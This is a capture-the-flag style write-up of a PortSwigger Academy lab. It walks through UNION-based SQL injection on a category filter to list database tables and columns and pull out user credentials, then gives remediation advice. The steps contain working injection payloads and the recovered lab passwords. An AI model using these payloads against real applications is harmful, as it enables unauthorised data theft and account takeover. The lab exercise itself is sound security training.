<img width="1917" height="1141" alt="SQL-2" src="https://github.com/user-attachments/assets/10f66fa2-c9f3-4c3b-b23c-4d71c6492c06" />

# Lab 02: SQL Injection — Listing the Database Contents on Non-Oracle Databases

**Category:** SQL Injection  
**Difficulty:** Practitioner  
**Status:** ✅ Solved

## Target
PortSwigger Web Security Academy  
https://portswigger.net/web-security/sql-injection/examining-the-database/lab-listing-database-contents-non-oracle

## Vulnerability
The `category` parameter in the `GET /filter?category=` request is vulnerable to SQL injection, allowing an attacker to enumerate the database schema and extract arbitrary table data via UNION-based injection.

## Steps

1. Confirmed injection point by appending a single quote:  
   `GET /filter?category=Pets'` → 500 Internal Server Error

2. Determined number of columns using ORDER BY:
   - `ORDER BY 2` → 200 OK
   - `ORDER BY 3` → 500 Internal Server Error  
   → Table has 2 columns

3. Confirmed UNION SELECT works:  
   `Pets' UNION SELECT NULL,NULL-- -` → 200 OK (empty row returned)

4. Enumerated application tables:  
   `Pets' UNION SELECT table_name,NULL FROM information_schema.tables WHERE table_schema=current_schema()-- -`  
   → Found table: `users_krioxn`

5. Enumerated columns of that table:  
   `Pets' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users_krioxn'-- -`  
   → Found columns: `username_fqlcft`, `password_eoorzx`, `email`

6. Extracted credentials:  
   `Pets' UNION SELECT username_fqlcft, password_eoorzx FROM users_krioxn-- -`

   | username      | password             |
   |---------------|----------------------|
   | wiener        | n2zte62wyh2tlkkcdp8f |
   | administrator | uufqf7gz4wht1815bdcq |
   | carlos        | 4f50caqk53k67n2n5i52 |

7. Logged in as `administrator` with the extracted password via "My account" → Lab **Solved**.

## Impact
An attacker can extract arbitrary data from the database, including usernames and plaintext passwords, leading to full account takeover (including administrative accounts).

## Remediation
- Use parameterized queries (prepared statements) instead of string concatenation.
- Apply least-privilege database accounts.
- Never store passwords in plaintext — use salted hashing (e.g. bcrypt).
